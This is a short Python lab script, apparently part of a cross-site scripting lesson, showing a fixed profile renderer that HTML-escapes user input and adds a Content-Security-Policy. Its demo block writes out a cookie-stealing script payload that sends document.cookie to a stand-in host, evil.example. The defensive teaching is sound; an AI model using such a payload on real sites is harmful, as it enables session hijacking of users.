#!/usr/bin/env python3
"""
✅ FIXED HTML rendering — LAB ONLY. Pure Python 3 stdlib (html), offline, no deps.

Two layers:
  - CONTEXT-AWARE OUTPUT ENCODING: user input is HTML-escaped (html.escape) before it enters the
    markup, so < > " & become entities and a <script> payload becomes inert text, and
  - a restrictive Content-Security-Policy is set as defense-in-depth.
The same payload now renders as visible text, not an executable tag.

Run:  python3 fixed_render.py
See ../../XSS.md.
"""
import html

CANARY = "CANARY-7F3A"
CSP = "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'"


def render_profile(display_name):
    safe = html.escape(display_name, quote=True)   # FIX: encode for HTML context
    body = (
        "<!doctype html><html><head><title>Profile</title>"
        f"<meta http-equiv=\"Content-Security-Policy\" content=\"{CSP}\"></head>"
        f"<body><h1>Welcome, {safe}</h1></body></html>"
    )
    return body


def script_executes(html_str):
    return "<script>" in html_str.lower()


if __name__ == "__main__":
    payload = "<script>fetch('//evil.example/?c='+document.cookie)</script>"
    out = render_profile(payload)
    print("[*] rendered HTML (encoded):")
    print("   ", out)
    print(f"\n[*] attacker <script> survives as an executable tag? {script_executes(out)}")
    print(f"\n[=] Output-encoded (payload shown as inert text) + CSP as defense-in-depth → no execution,")
    print(f"    session ({CANARY}) not reachable. Encode for the output context every time. Closed.")
